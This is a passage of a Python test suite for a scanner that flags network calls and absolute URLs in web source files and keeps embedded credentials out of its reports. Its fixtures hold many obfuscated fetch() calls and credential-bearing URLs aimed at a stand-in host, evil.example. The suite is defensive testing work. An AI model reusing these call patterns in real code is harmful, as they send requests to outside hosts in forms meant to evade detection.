        self.flags("src/i.html", '<script type="importmap">{"imports": {"a": ' + deep + '}}</script>',
                   "absolute-url evil.example")
        self.assertEqual(self.clean("src/i.html", '<script type="importmap">{"imports": {"a": ' +
                                    "[" * 100000 + '"/x.js"' + "]" * 100000 + '}}</script>'), 1)

    @unittest.skipIf(os.name == "nt", "symlinks")
    def test_a_symlink_inside_a_configured_path_is_reported(self):
        # 4962860078: a link in the middle of a configured path, not only at its end.
        (self.repo / "real" / "sub").mkdir(parents=True)
        (self.repo / "real" / "sub" / "a.js").write_text("fetch('https://evil.example')\n")
        (self.repo / "link").symlink_to(self.repo / "real")
        self.config["paths"] = ["link/sub"]
        self.flags("src/x.js", "", "link/sub: symlink")
        self.config["paths"] = ["real/sub"]
        self.flags("src/x.js", "", "real/sub/a.js: fetch")

    @unittest.skipIf(os.name == "nt" or (hasattr(os, "geteuid") and os.geteuid() == 0), "permissions")
    def test_an_unreadable_directory_fails_the_module(self):
        # 4962860150: os.walk would skip it silently; a sibling file then made the scan look whole.
        self.write("src/ok.js", "const a = 1;\n")
        hidden = self.repo / "src" / "hidden"
        hidden.mkdir()
        (hidden / "a.js").write_text("fetch('https://evil.example')\n")
        hidden.chmod(0)
        self.addCleanup(hidden.chmod, 0o755)
        with self.assertRaises(kit.KitError) as caught:
            self.run_module()
        self.assertIn("src/hidden", str(caught.exception))

    def test_an_unreadable_directory_fails_the_module_via_walk_error(self):
        # Same as above, independent of the user (CI may run as root): os.walk's error is raised.
        self.write("src/ok.js", "const a = 1;\n")
        real = kit.os.walk
        def walk(top, *a, onerror=None, **k):
            if onerror:
                onerror(PermissionError(13, "Permission denied", str(Path(top) / "hidden")))
            return real(top, *a, onerror=onerror, **k)
        kit.os.walk = walk
        try:
            with self.assertRaises(kit.KitError) as caught:
                self.run_module()
        finally:
            kit.os.walk = real
        self.assertIn("src/hidden", str(caught.exception))


class CodexReview8094a5a(unittest.TestCase):
    """Codex's code and security reviews of 8094a5a, and Copilot's 4962859549 on c6c400b: each
    finding's must-flag cases and decoys."""
    setUp, write, run_module, flags, clean = (OfflinePromise.setUp, OfflinePromise.write, OfflinePromise.run_module,
                                              OfflinePromise.flags, OfflinePromise.clean)

    def test_credentials_past_a_parenthesis_or_quote_never_reach_the_report(self):
        # 4966270336: URL_HOST stops at ")" (and quotes), which userinfo may hold.
        for rel, text in [("src/i.html", '<img src="https://alice:secret)rest@evil.example/x">'),
                          ("src/i.html", "<img src=\"https://alice:se'cret@evil.example/x\">"),
                          ("src/s.css", "a{background:url('https://alice:secret)rest@evil.example/a.png')}"),
                          ("src/app.js", "import x from 'https://tok)en@evil.example/x.js';\n")]:
            with self.subTest(text=text):
                message = self.flags(rel, text, "absolute-url userinfo@evil.example")
                for secret in ("alice", "secret", "se'", "tok"):
                    self.assertNotIn(secret, message)
                (self.repo / rel).unlink()

    def test_credential_decoys_keep_their_host(self):
        # Minified CSS and a link whose text starts with "@" name the URL's own host, as before.
        for rel, text in [("src/s.css", "a{background:url(https://cdn.example)}@media print{a{color:red}}"),
                          ("src/s.css", "a{background:url(https://cdn.example);}@font-face{x:y}"),
                          ("src/i.html", '<a href="https://cdn.example">@me</a>'),
                          ("src/i.html", '<img src="https://cdn.example" alt="@me">')]:
            with self.subTest(text=text):
                message = self.flags(rel, text, "absolute-url cdn.example")
                self.assertNotIn("userinfo", message)
                (self.repo / rel).unlink()

    def test_deep_import_map_strings_are_json_decoded(self):
        # 4966270349: the fallback reads each string as the browser decodes it.
        deep = "[" * 10000 + "]" * 10000
        for target in ("\\u0068ttps://evil.example/x.js", "https:\\/\\/evil.example/x.js", "\\/\\/evil.example/x.js"):
            with self.subTest(target=target):
                self.flags("src/i.html", '<script type="importmap">{"imports": {"x": "' + target + '"}, "z": '
                           + deep + '}</script><script type="module">import "x";</script>',
                           "absolute-url evil.example")
        self.assertEqual(self.clean("src/i.html", '<script type="importmap">{"imports": {"x": "\\u002fx.js"}, "z": '
                                    + deep + '}</script>'), 1)

    def test_parenthesized_global_receivers_fail(self):
        # 4966360919: parentheses around a global receiver are transparent.
        for rel, text in [("src/app.js", "(globalThis).fetch('https://evil.example');\n"),
                          ("src/app.js", "(window).fetch(u);\n"),
                          ("src/app.js", "((self)).fetch(u);\n"),
                          ("src/app.js", "( window.self ).fetch(u);\n"),
                          ("src/app.js", "(window).self.fetch(u);\n"),
                          ("src/app.js", "(window)?.fetch?.(u);\n"),
                          ("src/app.js", "const f = (globalThis).fetch;\n"),
                          ("src/app.ts", "(globalThis as any).x; (window).fetch(u as string);\n"),
                          ("src/i.html", '<button onclick="(window).fetch(u)">x</button>')]:
            with self.subTest(text=text):
                self.flags(rel, text, "fetch")
                (self.repo / rel).unlink()

    def test_parenthesized_receiver_decoys_pass(self):
        self.assertEqual(self.clean("src/app.js", "(api).fetch(u);\n(this.store).fetch();\n(windows).fetch(u);\n"
                                    "(window).location.reload();\n(window.repo).fetch(u);\n"), 1)

    def test_parenthesized_global_receivers_stay_linear(self):
        def cost(n):
            text = "(" * n + "window" + " )" * n + ".x;\n" + ("(api" + " )" * 50 + ".fetch(u);\n") * (n // 10)
            start = time.perf_counter()
            kit._offline_web(text, False, False, None, False)
            return time.perf_counter() - start
        small, large = cost(2000), cost(8000)
        self.assertLess(large, max(small * 12, 0.5))

    def test_a_conditional_or_case_fetch_is_a_call(self):
        # Copilot 4962859549: "*" and "," start a member only in a member list.
        for text in ["const r = ok ? 2 * fetch(u) : 0;\n",
                     "switch (x) { case 0, fetch(u): break; }\n",
                     "const r = ok ? a * fetch(u) : 0;\n",
                     "x = { a: c ? 2 * fetch(u) : 3 };\n"]:
            with self.subTest(text=text):
                self.flags("src/app.js", text, "fetch")
        self.flags("src/app.ts", "const r = ok ? 2 * fetch(u) : 0;\n", "fetch")

    def test_member_decoys_still_pass(self):
        for rel, text in [("src/app.js", "class R { a() {} *fetch(id) { yield id; } }\n"),
                          ("src/app.js", "const o = { a: x?.y, fetch(id) { return id; } };\n"),
                          ("src/app.js", "const o = { a: x ?? y, *fetch(id) { yield id; } };\n"),
                          ("src/app.js", "const o = { a: c ? 1 : 2, fetch(id) { return id; } };\n"),
                          ("src/app.ts", "interface I { a: string, fetch(id: string): Promise<T>; }\n"),
                          ("src/app.ts", "type T = { a(): void, fetch(id): R };\n"),
                          ("src/app.ts", "class R { static *fetch(id): Generator<number> { yield 1; } }\n")]:
            with self.subTest(text=text):
                self.assertEqual(self.clean(rel, text), 1)
                (self.repo / rel).unlink()


class CodexReview0defa41(unittest.TestCase):
    """Codex's code and security reviews of 0defa41, and Copilot's last three findings on c6c400b:
    each finding's must-flag cases, decoys and growth."""
    setUp, write, run_module, flags, clean = (OfflinePromise.setUp, OfflinePromise.write, OfflinePromise.run_module,
                                              OfflinePromise.flags, OfflinePromise.clean)

    def grows_linearly(self, run, small=4000, factor=8):
        """run(n) must not cost much more than factor times as much on factor times the input (a
        quadratic one costs factor squared). The best of three, so a busy machine doesn't fail it."""
        def cost(n):
            best = float("inf")
            for _ in range(3):
                start = time.perf_counter()
                run(n)
                best = min(best, time.perf_counter() - start)
            return best
        self.assertLess(cost(small * factor), max(cost(small) * factor * 3, 0.1))

    def test_no_userinfo_character_lets_a_credential_into_the_report(self):
        # 4969411949 (P1): userinfo may hold ; , { } < > and spaces, and run past 512 characters.
        long = "x" * 600
        for rel, text in [("src/i.html", '<img src="https://alice:secret)rest;more@evil.example/x">'),
                          ("src/i.html", '<img src="https://alice:secret)a,b@evil.example/x">'),
                          ("src/i.html", '<img src="https://alice:secret){a}@evil.example/x">'),
                          ("src/i.html", '<img src="https://alice:secret more@evil.example/x">'),
                          ("src/i.html", '<img src="https://alice:secret>more@evil.example/x">'),
                          ("src/i.html", '<img src="https://alice:secret)' + long + '@evil.example/x">'),
                          ("src/i.html", "<img src=https://alice:secret)rest;more@evil.example/x>"),
                          ("src/i.html", '<img srcset="https://alice:secret)a;b@evil.example/x 2x">'),
                          ("src/i.html", '<a ping="https://alice:secret)a;b@evil.example/x">a</a>'),
                          ("src/s.css", "a{background:url('https://alice:secret);{b}@evil.example/a.png')}"),
                          ("src/app.js", "import x from 'https://alice:secret),b@evil.example/x.js';\n"),
                          ("src/app.js", "new Worker('https://alice:secret\\'b@evil.example/x.js');\n")]:
            with self.subTest(text=text[:70]):
                message = self.flags(rel, text, "absolute-url userinfo@evil.example")
                for secret in ("alice", "secret"):
                    self.assertNotIn(secret, message)
                (self.repo / rel).unlink()

    def test_an_authority_that_cannot_be_read_names_nothing(self):
        # A port is digits: anything else after the ":" may be a password whose "@" is elsewhere (a
        # concatenation, an entity). So is a run whose end is out of reach.
        for rel, text in [("src/app.js", "new Worker('https://alice:secret' + '@evil.example/x.js');\n"),
                          ("src/i.html", '<img src="https://alice:secret&#64;evil.example/x">'),
                          ("src/i.html", '<img src="https://alice)' + "x" * 9000 + '@evil.example/x">')]:
            with self.subTest(text=text[:60]):
                message = self.flags(rel, text, "absolute-url userinfo@")
                for secret in ("alice", "secret"):
                    self.assertNotIn(secret, message)
                (self.repo / rel).unlink()

    def test_ordinary_hosts_keep_their_names(self):
        for rel, text, name in [
                ("src/s.css", "a{background:url(https://cdn.example)}@media print{a{color:red}}", "cdn.example"),
                ("src/s.css", "a{background:url( https://cdn.example );}@font-face{x:y}", "cdn.example"),
                ("src/s.css", "@import 'https://cdn.example';@media print{a{color:red}}", "cdn.example"),
                ("src/i.html", '<a href="https://cdn.example">@me</a>', "cdn.example"),
                ("src/i.html", "<a href=https://cdn.example>@me</a>", "cdn.example"),
                ("src/i.html", '<img src="https://cdn.example" alt="@me">', "cdn.example"),
                ("src/i.html", '<img src="http://localhost:8000/x">', "localhost:8000"),
                ("src/i.html", '<img src="http://[::1]:8000/x">', "[::1]:8000"),
                ("src/app.js", "import x from 'https://cdn.example/@scope/x@1.2.3';\n", "cdn.example"),
                ("src/app.js", "new Worker(`http://localhost:${port}/x.js`);\n", "localhost:${port}"),
                ("src/a.py", "page = \"<img src=\\\"https://cdn.example\\\" alt=\\\"@me\\\">\"\n", "cdn.example"),
                ("src/a.py", "page = f'<img src=\"http://127.0.0.1:{port}/x\">'\n", "127.0.0.1:{port}")]:
            with self.subTest(text=text):
                message = self.flags(rel, text, "absolute-url " + name)
                self.assertNotIn("userinfo", message)
                (self.repo / rel).unlink()

    def test_reading_authorities_stays_linear(self):
        self.grows_linearly(lambda n: kit._absolute_urls(")src=http:a" * n), 1000)
        self.grows_linearly(lambda n: kit._absolute_urls("src='http:a " * n), 1000)
        self.grows_linearly(lambda n: kit._absolute_urls('<img src="https://' + "[a]" * n + ':x">'), 1000)

    def test_a_case_or_conditional_call_behind_nested_brackets_is_a_call(self):
        # 4969411960: a nested group, or a conditional's ":", hid the enclosing "case" or "?".
        for text in ["switch (x) { case f({a: 0}), fetch(u): break; }\n",
                     "switch (x) { case {a: 0}.a, fetch(u): break; }\n",
                     "switch (x) { case c ? 1 : 2, fetch(u): break; }\n",
                     "switch (x) { case (() => { a(); return 1; })(), fetch(u): { break; } }\n",
                     "const r = ok ? f({a: 0}) * fetch(u) : 0;\n",
                     "const r = a ? b ? 1 : 2 * fetch(u) : 0;\n",
                     "const r = a ? {b: 1}.b * fetch(u) : 0;\n"]:
            with self.subTest(text=text):
                self.flags("src/app.js", text, "fetch")
                self.flags("src/app.ts", text, "src/app.ts: fetch")
                (self.repo / "src/app.ts").unlink()

    def test_members_after_nested_brackets_still_pass(self):
        pad = ", ".join(f"key{i}: {i}" for i in range(200))
        for rel, text in [("src/app.js", "const o = { a: f({b: 1}), fetch(id) { return id; } };\n"),
                          ("src/app.js", "const o = { a: c ? {b: 1} : [2], fetch(id) { return id; } };\n"),
                          ("src/app.js", "const o = { case: 1, fetch(id) { return id; } };\n"),
                          ("src/app.js", "const o = { a: x.case, fetch(id) { return id; } };\n"),
                          ("src/app.js", "switch (x) { case 0: o = { a: 1, fetch(id) { return id; } }; }\n"),
                          ("src/app.js", "const o = { " + pad.replace(":", ": x +") + ", fetch(id) { return id; } };\n"),
                          ("src/app.ts", "interface I { a?: string, b?(x): void, fetch(id): T }\n"),
                          ("src/app.js", "class R { a() { return c ? 1 : 2; } *fetch(id) { yield id; } }\n")]:
            with self.subTest(text=text[:80]):
                self.assertEqual(self.clean(rel, text), 1)
                (self.repo / rel).unlink()

    def test_member_lists_stay_linear(self):
        self.grows_linearly(lambda n: kit._offline_script("o = {" + "a: 1, fetch(id) {}, " * n + "};", False), 500)

    def test_typescript_wrappers_on_a_global_receiver_fail(self):
        # 4969498206: TypeScript erases "as", "satisfies", "!" and <T>, so the call is global fetch.
        for text in ["(globalThis as any).fetch('https://evil.example');\n",
                     "(window as Window).fetch(u);\n",
                     "(globalThis!).fetch(u);\n",
                     "(window as unknown as Record<string, any>).fetch(u);\n",
                     "(globalThis as { x: (a: number) => void } & Window).fetch(u);\n",
                     "((self) as any).fetch(u);\n",
                     "((window as any)).fetch?.(u);\n",
                     "(0, window as any).fetch(u);\n",
                     "(window satisfies Window).fetch(u);\n",
                     "(<any>window).fetch(u);\n",
                     "(window.self as any).fetch(u);\n",
                     "(window as any)!.fetch(u);\n",
                     "(window as any)\n  .self.fetch(u);\n",
                     "window!.fetch(u);\n",
                     "window!.self!.fetch(u);\n"]:
            with self.subTest(text=text):
                self.flags("src/app.ts", text, "fetch")
        (self.repo / "src/app.ts").unlink()
        self.flags("src/App.vue", '<script lang="ts">(window as any).fetch(u)</script>', "fetch")

    def test_wrapped_receiver_decoys_pass(self):
        self.assertEqual(self.clean("src/app.ts", "(api as any).fetch(u);\n(repo!).fetch(u);\nrepo!.fetch(u);\n"
                                    "(windows as any).fetch(u);\n(a.window as any).fetch(u);\n"
                                    "(window as any).location.reload();\n(window.repo as Repo).fetch(u);\n"
                                    "const w = (window as any).x; (store as Store).fetch();\n"), 1)

    def test_wrapped_receivers_stay_linear(self):
        self.grows_linearly(lambda n: kit._offline_script("(" * n + "window as any" + ")" * n + ".x;"
                                                          + "(api as any).fetch(u);" * n, False), 500)

    def test_parenthesized_top_level_this_is_the_global_object(self):
        for source in ["(this).fetch(u);\n", "((this)).fetch('https://evil.example');\n", "( this )?.fetch(u);\n",
                       "(0, this).fetch(u);\n", "if (a) { (this).fetch(u); }\n", "x = (this).fetch(u);\n",
                       "void (this).fetch(u);\n", "if (ready) (this).fetch(u);\n", "this.window.fetch(u);\n", "(this).self.fetch(u);\n"]:
            with self.subTest(source=source):
                self.flags("src/a.js", source, "fetch")
                (self.repo / "src/a.js").unlink()
                self.flags("src/i.html", f"<script>{source}</script>", "fetch")
                (self.repo / "src/i.html").unlink()

    def test_parenthesized_this_decoys_pass(self):
        for source in ["function f(){ return (this).fetch(u); }\n", "class C { m() { (this).fetch(u); } }\n",
                       "wrap(this).fetch(u);\n", "wrap(a)(this).fetch(u);\n", "wrap((this)).fetch(u);\n", "(wrap(this)).fetch(u);\n",
                       "this.api.fetch(u);\n", "(this.api).fetch(u);\n"]:
            with self.subTest(source=source):
                self.assertEqual(self.clean("src/a.js", source), 1)
        self.assertEqual(self.clean("src/a.mjs", "(this).fetch(u);\n"), 2)

    def test_same_origin_applies_to_a_top_level_this_fetch(self):
        # Copilot 4962860290: this.fetch('/api/week') is window.fetch('/api/week').
        self.config["same_origin_fetch"] = True
        cases = [("src/a.js", "{}"), ("src/i.html", "<script>{}</script>"),
                 ("src/i.html", '<script src="data:text/javascript,{}"></script>'),
                 ("src/i.svg", '<svg xmlns="http://www.w3.org/2000/svg"><script>{}</script></svg>')]
        for rel, page in cases:
            for source in ["this.fetch('/api/week');", "this.fetch('/api/' + route);", "this.fetch('/api/week', o);"]:
                with self.subTest(rel=rel, source=source):
                    self.assertEqual(self.clean(rel, page.replace("{}", source.replace("+", "%2B") if "data:" in page
                                                                  else source)), 1)
            for source in ["this.fetch('https://evil.example');", "this.fetch('//evil.example');", "this.fetch(u);",
                           "this.fetch('/' + host);", "this.fetch('/api/' + r ? u : v);", "g = this.fetch;",
                           "this.fetch('/api/week'); this.fetch(u);"]:
                with self.subTest(rel=rel, source=source):
                    self.flags(rel, page.replace("{}", source.replace("+", "%2B") if "data:" in page else source), "fetch")
            (self.repo / rel).unlink()
        self.config["same_origin_fetch"] = False
        self.flags("src/a.js", "this.fetch('/api/week');", "fetch")

    def test_many_divisions_stay_linear(self):
        # Copilot 4962859633: the scanned prefix was copied at every "/".
        self.grows_linearly(lambda n: kit.code_only("a = b / c;\n" * n, False), 4000)
        # A quote that opens no string (an apostrophe after a misread) must not restart the prefix.
        self.grows_linearly(lambda n: kit.code_only("a = b / c; d'\n" * n, False), 4000)

    def test_many_scripts_without_a_comment_close_stay_linear(self):
        # Copilot 4962859929: each script searched the rest of the page for "-->".
        def walk(body):
            def run(n):
                text, i = ("<script>" + body + "</script>") * n, 0
                while (i := text.find("<script>", i)) >= 0:
                    i = kit._script_data_end(text, i + 8)
            return run
        self.grows_linearly(walk("a"), 4000)
        self.grows_linearly(walk("<!-- a"), 4000)

    def test_script_escape_states_are_unchanged(self):
        for text, rest in [("a</script>b", "</script>b"), ("<!-- <script> </script> --></script>b", "</script>b"),
                           ("<!-- <script> --></script>b", "</script>b"), ("--> <!-- </script>b", "</script>b"),
                           ("<!--> <script></script>b", "</script>b"), ("<!-- <script></script>b", ""),
                           ("<!-- <script></script> </script>b", "</script>b"), ("<!-- x --> <script></script>b", "</script>b")]:
            with self.subTest(text=text):
                self.assertEqual(text[kit._script_data_end(text, 0):], rest)


class CodexReview3009ea8(unittest.TestCase):
    """Codex's code and security reviews of 3009ea8: each finding's must-flag cases, decoys and growth."""
    setUp, write, run_module, flags, clean = (OfflinePromise.setUp, OfflinePromise.write, OfflinePromise.run_module,
                                              OfflinePromise.flags, OfflinePromise.clean)
    grows_linearly = CodexReview0defa41.grows_linearly

    def test_an_encoded_at_sign_never_lets_a_credential_into_the_report(self):
        # 4971667071 (P1): the raw reading of alice:1234)&#64;host stopped at ")" and printed
        # "alice:1234", a password of digits that looks like a port.
        for rel, text in [("src/i.html", '<img src="https://alice:1234)&#64;evil.example/x">'),
                          ("src/i.html", '<img src="https://alice:1234)&#x40;evil.example/x">'),
                          ("src/i.html", '<img src="https://alice:1234)&commat;evil.example/x">'),
                          ("src/i.html", '<img src="https://alice)&#64;evil.example/x">'),
                          ("src/i.html", '<img src="https://alice:1234&#64;evil.example/x">'),
                          ("src/i.html", '<a ping="https://alice:1234)&#64;evil.example/x">a</a>'),
                          ("src/i.html", "<iframe srcdoc=\"<img src='https://alice:1234)&amp;#64;evil.example/x'>\"></iframe>"),
                          # An encoded or escaped quote is part of the value it sits in.
                          ("src/i.html", '<img src="https://alice:1234&quot;@evil.example/x">'),
                          ("src/i.html", '<img src="https://alice:1234&#34;&#64;evil.example/x">'),
                          ("src/i.html", '<meta http-equiv=refresh content="0;url=https://alice:1234&quot;@evil.example/x">'),
                          ("src/s.css", "a{background:url('https://alice:1234\\'@evil.example/x')}"),
                          ("src/s.css", "a{background:url('https://alice:1234)\\40 evil.example/x')}"),
                          ("src/app.js", "new Worker('https://alice:1234\\x40evil.example/x.js');\n"),
                          ("src/app.js", "new Worker('https://alice:1234)\\u0040evil.example/x.js');\n"),
                          ("src/app.js", "new Worker('https://a@alice:1234\\u{40}evil.example/x.js');\n"),
                          ("src/app.js", "e.innerHTML = '<p style=\"background:url(https://alice\\x40evil.example/x)\">';\n")]:
            with self.subTest(text=text):
                message = self.flags(rel, text, "absolute-url ")
                for secret in ("alice", "1234"):
                    self.assertNotIn(secret, message)
                (self.repo / rel).unlink()

    def test_encoded_decoys_keep_their_host(self):
        for rel, text in [("src/i.html", '<img src="https://cdn&#46;example/x">'),
                          ("src/i.html", '<p style="background:url(&quot;https://cdn.example&quot;)">@me</p>'),
                          ("src/i.html", '<a href="https://cdn.example">&#64;me</a>'),
                          ("src/i.html", '<a href="https://cdn.example/&#64;me">me</a>'),
                          ("src/i.html", '<meta http-equiv=refresh content="0;url=\'https://cdn.example\'">'),
                          ("src/s.css", "a{background:url(https://cdn\\.example/x)}"),
                          ("src/app.js", "e.innerHTML = '<img src=\\'https://cdn.example\\'>\\n@me';\n")]:
            with self.subTest(text=text):
                message = self.flags(rel, text, "absolute-url cdn.example")
                self.assertNotIn("userinfo", message)
                (self.repo / rel).unlink()

    def test_a_credential_does_not_rename_another_host(self):
        message = self.flags("src/i.html", '<img src="https://alice:1234)&#64;evil.example/x"><img src="http://localhost:8000/x">',
                             "absolute-url localhost:8000", "absolute-url userinfo@")
        self.assertNotIn("alice", message)

    def test_a_method_named_case_is_not_a_switch_label(self):
        # 4971667085: only a switch body holds case clauses.
        for rel, text in [("src/app.js", "const obj = { case() {}, fetch(id) { return id; } };\n"),
                          ("src/app.js", "const obj = { case(a) { return a; }, b: 1, fetch(id) { return id; } };\n"),
                          ("src/app.js", "const obj = { async case() {}, fetch(id) { return id; } };\n"),
                          ("src/app.js", "class R { case() {} *fetch(id) { yield id; } }\n"),
                          ("src/app.js", "const obj = { switch(x) { return x; }, case() {}, fetch(id) { return id; } };\n"),
                          ("src/app.js", "switch (x) { case 0: o = { case() {}, fetch(id) { return id; } }; }\n"),
                          ("src/app.ts", "interface I { case(): void, fetch(id): T }\n")]:
            with self.subTest(text=text):
                self.assertEqual(self.clean(rel, text), 1)
                (self.repo / rel).unlink()

    def test_switch_labels_are_still_calls(self):
        for text in ["switch (x) { case 0, fetch(u): break; }\n", "switch (x) { case (0), fetch(u): break; }\n",
                     "switch(f(x)) /* c */ {\n  case 1: y(); break;\n  case 0, fetch(u): { break; } }\n",
                     "switch // c\n (x) { default: case 0, fetch(u): break; }\n",
                     "switch (x) { case 0: switch (y) { case 1, fetch(u): break; } }\n",
                     "switch (x) { case 0: { z(); } case 1, fetch(u): break; }\n"]:
            with self.subTest(text=text):
                self.flags("src/app.js", text, "fetch")

    def test_switches_and_references_stay_linear(self):
        self.grows_linearly(lambda n: kit._offline_script("switch (x) { case 0: fetch(u); }\n" * n, False), 500)
        self.grows_linearly(lambda n: kit._offline_script("switch " + " " * n + "(x) { case 0: fetch(u); }", False), 4000)
        self.grows_linearly(lambda n: kit._absolute_urls('<img src="https://a' + "&#46;b" * n + '">'), 500)
        self.grows_linearly(lambda n: kit._absolute_urls('<img src="https://a:1&quot;@b.example/">' * n), 200)

    # --- 4971719640 (security): gitlinks -------------------------------------------------------

    def git(self, *args):
        subprocess.run(["git", "-C", str(self.repo), *args], check=True, capture_output=True)

    def gitlink(self, rel):
        (self.repo / rel).mkdir(parents=True, exist_ok=True)
        self.git("update-index", "--add", "--cacheinfo", "160000," + "1" * 40 + "," + rel)

    def test_a_submodule_under_an_offline_path_fails(self):
        self.git("init", "-q")
        self.write("src/a.py", "x = 1\n")
        self.assertEqual(self.run_module(), 1)
        self.gitlink("src/vendor/sub dir")
        with self.assertRaisesRegex(kit.KitError, "src/vendor/sub dir: submodule"):
            self.run_module()
        # One allow line clears it, as for any other finding.
        self.config["allow"] = [{"path": "src/vendor/sub dir", "match": "submodule", "reason": "data only"}]
        self.assertEqual(self.run_module(), 1)

    def test_a_configured_path_that_is_or_is_inside_a_submodule_fails(self):
        self.git("init", "-q")
        self.gitlink("src/sub")
        self.write("src/sub/lib/a.py", "x = 1\n")
        for path in ("src/sub", "src/sub/lib"):
            with self.subTest(path=path):
                self.config["paths"] = [path]
                with self.assertRaisesRegex(kit.KitError, "src/sub: submodule"):
                    self.run_module()

    def test_a_submodule_elsewhere_passes(self):
        self.git("init", "-q")
        self.write("src/a.py", "x = 1\n")
        self.gitlink("src2/sub")
        self.assertEqual(self.run_module(), 1)

    def test_an_unreadable_index_fails_closed(self):
        self.git("init", "-q")
        self.write("src/a.py", "x = 1\n")
        (self.repo / ".git/index").write_bytes(b"not an index")
        with self.assertRaisesRegex(kit.KitError, "git ls-files failed"):
            self.run_module()


class CodexReviewf45114b(unittest.TestCase):
    """Codex's code review of f45114b: many distinct URLs in one file stay linear, and the indexed
    credential lookup renames exactly the hosts the pairwise one did."""

    grows_linearly = CodexReview0defa41.grows_linearly

    def test_many_distinct_credentials_stay_linear(self):
        # 4973325602: every host was compared with every credential prefix in the file.
        for url in ("https://user{i}:1234@cdn.example/x", "https://user{i}:1234@h{i}.example/x"):
            with self.subTest(url=url):
                self.grows_linearly(lambda n: kit._absolute_urls(
                    "".join('<img src="' + url.format(i=i) + '">\n' for i in range(n))), 1000)

    def test_the_indexed_lookup_matches_the_pairwise_one(self):
        def pairwise(found, leads):
            leads = [lead for lead in leads if lead]
            def safe(what):
                host = what.partition("absolute-url ")[2]
                if not host or host.startswith("userinfo@") or not any(
                        host.startswith(x) or x.startswith(host) for x in leads):
                    return what
                return "absolute-url userinfo@(unreadable)"
            return [safe(what) for what in found]
        words = ["".join(w) for n in range(1, 5) for w in itertools.product("a.:", repeat=n)] + ["a\uffff", "\U0010ffff"]
        found = ["absolute-url " + w for w in words] + ["fetch", "absolute-url userinfo@a", "absolute-url "]
        chosen = random.Random(33)
        for size in (0, 1, 2, 3, 8, 30):
            for _ in range(60):
                leads = set(chosen.sample(words, size)) | ({""} if chosen.random() < 0.3 else set())
                self.assertEqual(kit._without_credentials(found, leads), pairwise(found, leads), leads)
